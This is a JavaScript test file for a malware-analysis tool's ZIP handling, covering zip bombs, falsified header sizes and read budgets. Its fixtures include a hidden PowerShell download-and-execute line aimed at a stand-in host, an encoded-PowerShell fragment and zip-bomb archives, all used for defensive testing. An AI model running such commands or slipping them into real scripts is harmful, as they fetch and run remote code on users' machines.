'use strict';
// zip-members.test.js — every member of a ZIP is listed for the contents
// scan, whatever its compression ratio, and what is read of it is bounded
// by what really comes out (src/inner-files.js `fromZip` / `readZipEntry`).
//
// A ratio is no reason to leave a member out: any file can be padded until
// it compresses a hundredfold. The bounds are the per-file cap on the
// bytes that really come out (whatever the header declares), the load's
// archive budget, and the contents scan's own limits; a read that stops
// for one of them says why, on the member's row and, where the row alone
// does not explain it, on the container's findings.
//
// The archives are built here (tests/helpers/zip-damage.js `forge`): the
// sizes their headers declare are whatever each case needs.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const { loadModules } = require('../helpers/load-bundle.js');
const { forge } = require('../helpers/zip-damage.js');

const ctx = loadModules(
  ['vendor/pako.min.js', 'vendor/jszip.min.js', 'src/constants.js', 'src/decompressor.js',
    'src/renderers/ole-cfb-parser.js', 'src/vba-project.js', 'src/vba-utils.js', 'src/container-yara.js',
    'src/inner-files.js', 'src/ole-objects.js'],
  { expose: ['InnerFiles', 'OleObjects', 'JSZip', 'PARSER_LIMITS'] });
const { InnerFiles, OleObjects, JSZip, PARSER_LIMITS } = ctx;

const MiB = 1024 * 1024;
const CAP = PARSER_LIMITS.INNER_MAX_FILE_BYTES;

// Text a hundred times (and more) longer than it deflates to: a line,
// then spaces. `n` bytes in all.
const padded = (line, n) => Buffer.concat([Buffer.from(line), Buffer.alloc(n - line.length, 0x20)]);
const load = (buf) => JSZip.loadAsync(buf);
const said = (f) => Array.from(f.incomplete || [], x => `${x.severity}: ${x.what}`);

test('a member that compresses more than a hundredfold is listed and read whole', async () => {
  const text = padded('see http://example.invalid/payload.hta and powershell -enc SQBFAFgA\n', 2000068);
  const buf = forge([{ name: 'notes.txt', data: text }, { name: 'ok.txt', data: 'ok' }]);
  const zip = await load(buf);
  const e = zip.file('notes.txt');
  assert.ok(e._data.uncompressedSize / e._data.compressedSize > 100, 'the case is past MAX_RATIO');
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f });
  // Listed after the members that do not, so members that inflate to the
  // contents scan's limits cannot keep it from the rest.
  assert.deepEqual([...list.map(x => x.path)], ['ok.txt', 'notes.txt']);
  assert.equal(list[1].size, text.length);
  const out = await list[1].read();
  assert.equal(out.length, text.length);
  assert.ok(Buffer.from(out).equals(text));
  assert.deepEqual(said(f), []);
});

test('a member that declares a small size and inflates past the cap stops at the cap, said; the next one reads', async () => {
  // 40 MiB of zeros declared as 1,000 bytes, in both headers.
  const bomb = Buffer.alloc(40 * MiB);
  const buf = forge([
    { name: 'a.bin', data: bomb, cusize: 1000, lusize: 1000 },
    { name: 'b.txt', data: 'after the bomb' },
  ]);
  assert.ok(buf.length < 100 * 1024);
  const zip = await load(buf);
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f });
  assert.deepEqual([...list.map(x => [x.path, x.size])], [['a.bin', 1000], ['b.txt', 14]]);
  const info = {};
  await assert.rejects(InnerFiles.readZipEntry(zip.file('a.bin'), 0, null, info), (e) => e.innerWhy === 'size');
  // It stopped within a deflate block's output of the cap (deflate
  // gives at most ~1,030 bytes per input byte; JSZip feeds 16 KiB).
  assert.ok(info.got > CAP && info.got <= CAP + 17 * MiB, String(info.got));
  await assert.rejects(list[0].read(), (e) => e.innerWhy === 'size');
  assert.deepEqual(said(f), ['medium: a file in the ZIP archive unpacks to more than its header declares, past what Loupe reads of one file']);
  assert.match(f.incomplete[0].why, /^a\.bin: its header declares 1,000 bytes; Loupe stopped after /);
  assert.equal(Buffer.from(await list[1].read()).toString(), 'after the bomb');
});

test('a member whose header declares another size than it unpacks to is read as it unpacks, and said', async () => {
  const script = 'powershell -nop -w hidden -c "iex (New-Object Net.WebClient).DownloadString(\'http://example.invalid/a\')"\n'.repeat(40);
  const buf = forge([
    { name: 'small.ps1', data: script, cusize: 10 },              // declares less
    { name: 'large.txt', data: 'tiny', cusize: 5 * MiB },          // declares more
    // Broken before anything comes out: null (its row: unreadable).
    { name: 'broken.txt', data: 'hello', body: Buffer.from([0x07, 0xff, 0xff, 0xff]) },
  ]);
  const zip = await load(buf);
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f, label: 'the JAR' });
  // large.txt declares more than 100 times its stored size: listed last.
  assert.deepEqual([...list.map(x => x.path)], ['small.ps1', 'broken.txt', 'large.txt']);
  const a = await list[0].read();
  assert.equal(Buffer.from(a).toString(), script);
  const b = await list[2].read();
  assert.equal(Buffer.from(b).toString(), 'tiny');
  assert.equal(await list[1].read(), null);
  assert.deepEqual(said(f), ['medium: a file in the JAR does not unpack to the size its header declares: its data is damaged or cut short, or its header was changed; Loupe analysed what came out']);
  assert.match(f.incomplete[0].why, /^small\.ps1: its header declares 10 bytes; it unpacks to 4,200$/);
});

test('the archive budget stops reads: the member is a limit stop, said once on the container', async () => {
  const buf = forge([
    { name: 'a.txt', data: padded('a', 2 * MiB) },
    { name: 'b.txt', data: padded('b', 2 * MiB) },
    { name: 'c.txt', data: padded('c', 2 * MiB) },
  ]);
  const zip = await load(buf);
  let used = 0;
  const cap = 3 * MiB;
  ctx.window = { app: { _archiveBudget: {
    decoded(n) { used += n; return used <= cap; },
    get bytesLeft() { return Math.max(0, cap - used); },
    decodedReason: 'spent',
  } } };
  try {
    const f = {};
    const list = InnerFiles.fromZip(zip, null, { findings: f, label: 'the package' });
    assert.equal((await list[0].read()).length, 2 * MiB);
    await assert.rejects(list[1].read(), (e) => e.innerWhy === 'limit');
    await assert.rejects(list[2].read(), (e) => e.innerWhy === 'limit');
    assert.deepEqual(said(f), ['info: the package was unpacked only in part: the archive budget (bytes of files unpacked for analysis) was spent']);
    assert.match(f.incomplete[0].why, /^b\.txt and any file after it/);
  } finally {
    delete ctx.window;
  }
});

test('past MAX_ENTRIES the listing is cut, and said', async () => {
  const n = PARSER_LIMITS.MAX_ENTRIES + 5;
  const files = [];
  for (let i = 0; i < n; i++) files.push({ name: 'f' + i, data: '', store: true });
  const zip = await load(forge(files));
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f });
  assert.equal(list.length, PARSER_LIMITS.MAX_ENTRIES);
  assert.deepEqual(said(f), ['info: the ZIP archive lists more files than Loupe reads']);
  assert.match(f.incomplete[0].why, /^10,005 files; the first 10,000 are listed/);
  // With codeFirst the scripts come first, then the cut.
  const g = {};
  files.push({ name: 'run.js', data: 'x', store: true });
  const ordered = InnerFiles.fromZip(await load(forge(files)), null, { findings: g, codeFirst: true });
  assert.equal(ordered.length, PARSER_LIMITS.MAX_ENTRIES);
  assert.equal(ordered[0].path, 'run.js');
  assert.equal(said(g).length, 1);
});

test('readZipEntry: a stream that never ends is paused at the cap, never held whole', async () => {
  // A stand-in for JSZip's stream that gives 1 MiB a tick until paused:
  // a gigabyte if nothing stops it.
  let emitted = 0;
  let paused = false;
  const handlers = {};
  const stream = {
    on(ev, fn) { handlers[ev] = fn; return stream; },
    pause() { paused = true; },
    resume() {
      const tick = () => {
        if (paused || emitted >= 1024) return;
        emitted++;
        handlers.data(new Uint8Array(MiB));
        setImmediate(tick);
      };
      setImmediate(tick);
    },
  };
  const entry = { dir: false, internalStream: () => stream };
  await assert.rejects(InnerFiles.readZipEntry(entry, 8 * MiB), (e) => e.innerWhy === 'size');
  assert.ok(paused);
  assert.equal(emitted, 9);
  // Opening one from a view: the same, at MAX_UNCOMPRESSED.
  emitted = 0; paused = false;
  await assert.rejects(InnerFiles.openZipEntry(entry), (e) => e.innerWhy === 'size');
  assert.equal(emitted, PARSER_LIMITS.MAX_UNCOMPRESSED / MiB + 1);
  // And a member that will not come out says so.
  await assert.rejects(InnerFiles.openZipEntry({ dir: false, internalStream: () => { throw new Error('x'); } }), /damaged/);
});

// ── OOXML embeddings (OleObjects.fromZip) ──────────────────────────────────

test('an OOXML embedding past the cap is named, not dropped in silence, whatever its header declares', async () => {
  const big = OleObjects.MAX_EMBEDDING_BYTES;
  const buf = forge([
    { name: '[Content_Types].xml', data: '<Types/>' },
    // Declares more than the cap (and is small): not read, said.
    { name: 'word/embeddings/oleObject1.bin', data: 'x', cusize: big + 1 },
    // Declares 100 bytes and inflates past the cap: stopped, said.
    { name: 'word/embeddings/oleObject2.bin', data: Buffer.alloc(big + MiB), cusize: 100 },
    // Will not inflate.
    { name: 'word/embeddings/oleObject3.bin', data: 'y', body: Buffer.from([0x07, 0xff]) },
  ]);
  const objs = await OleObjects.fromZip(await load(buf));
  assert.equal(objs.length, 0);
  assert.deepEqual(Array.from(objs.notRead, x => [x.name, x.why]), [
    ['word/embeddings/oleObject1.bin', 'size'], ['word/embeddings/oleObject2.bin', 'size'], ['word/embeddings/oleObject3.bin', 'unreadable'],
  ]);
  const f = { externalRefs: [] };
  OleObjects.apply(f, objs);
  assert.deepEqual(said(f), [
    'medium: 2 embedded objects are larger than Loupe reads (32 MiB each, 64 MiB in all)',
    'medium: an embedded object could not be unpacked',
  ]);
});

// ── Through the Node build: listed, analysed, rated ─────────────────────────

const BUNDLE = path.join(__dirname, '..', '..', 'dist', 'loupe-mcp.js');

async function analyse(files) {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  const L = require(BUNDLE);
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-zipmem-'));
  const roots = L.LoupeFiles.makeRoots([tmp]);
  const an = L.LoupeAnalyser.create({ timeoutMs: 120000, memoryMb: 1024 });
  try {
    const out = {};
    for (const [name, bytes] of files) {
      const file = path.join(tmp, name);
      fs.writeFileSync(file, bytes);
      out[name] = (await an.open(L.LoupeFiles.locate(roots, file), { roots, refresh: true })).entry.report.root;
    }
    return out;
  } finally {
    await an.close();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
}
const member = (root, name) => root.children.find(c => c.kind === 'file' && c.name === name);

test('Node build: a padded script in a ZIP is listed, analysed, and the ZIP rates as the script does alone', async () => {
  const script = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'windows-scripts', 'encoded-powershell.bat'));
  const body = Buffer.concat([script, Buffer.alloc(400 * 1024, 0x20), Buffer.from('\r\n')]);
  const zipBytes = forge([{ name: 'run.bat', data: body }]);
  assert.ok(body.length / zlib.deflateRawSync(body).length > 100);
  const r = await analyse([['run.bat', body], ['padded.zip', zipBytes]]);
  const alone = r['run.bat'];
  assert.ok(['medium', 'high', 'critical'].includes(alone.severity), alone.severity);
  const m = member(r['padded.zip'], 'run.bat');
  assert.ok(m, 'run.bat is listed');
  assert.equal(m.analysis.status === 'skipped', false);
  assert.equal(m.severity, alone.severity);
  assert.equal(r['padded.zip'].severity, alone.severity);
});

test('Node build: a bomb member stops at the cap and is said; the member after it is analysed', async () => {
  const script = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'windows-scripts', 'encoded-powershell.bat'));
  const zipBytes = forge([
    { name: 'a.bin', data: Buffer.alloc(40 * MiB), cusize: 1000, lusize: 1000 },
    { name: 'run.bat', data: script },
  ]);
  const r = await analyse([['run.bat', script], ['bomb.zip', zipBytes]]);
  const root = r['bomb.zip'];
  const a = member(root, 'a.bin');
  assert.equal(a.analysis.status, 'skipped');
  assert.equal(a.analysis.why, 'size');
  assert.equal(member(root, 'run.bat').severity, r['run.bat'].severity);
  // Said on the archive: what the member's row alone does not explain.
  assert.ok(root.detections.some(d => /unpacks to more than its header declares/.test(d.text) && d.severity === 'medium'));
});

test('Node build: members that inflate to the limits come after the others, so a payload behind them is analysed', async () => {
  const script = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'windows-scripts', 'encoded-powershell.bat'));
  // Eight 40 MiB members of zeros (honest headers, over the per-file cap)
  // and eight of 1 MiB, then the payload under a name that says nothing.
  const files = [];
  for (let i = 0; i < 8; i++) files.push({ name: `big${i}.bin`, data: Buffer.alloc(40 * MiB) });
  for (let i = 0; i < 8; i++) files.push({ name: `pad${i}.dat`, data: Buffer.alloc(MiB) });
  files.push({ name: 'notes.txt', data: script });
  const r = await analyse([['notes.txt', script], ['many.zip', forge(files)]]);
  const root = r['many.zip'];
  assert.equal(root.severity, r['notes.txt'].severity);
  const names = root.children.filter(c => c.kind === 'file').map(c => c.name);
  assert.equal(names[0], 'notes.txt');
  assert.equal(names.length, 17);
  const big = member(root, 'big0.bin');
  assert.equal(big.analysis.status, 'skipped');
  assert.equal(big.analysis.why, 'size');
});
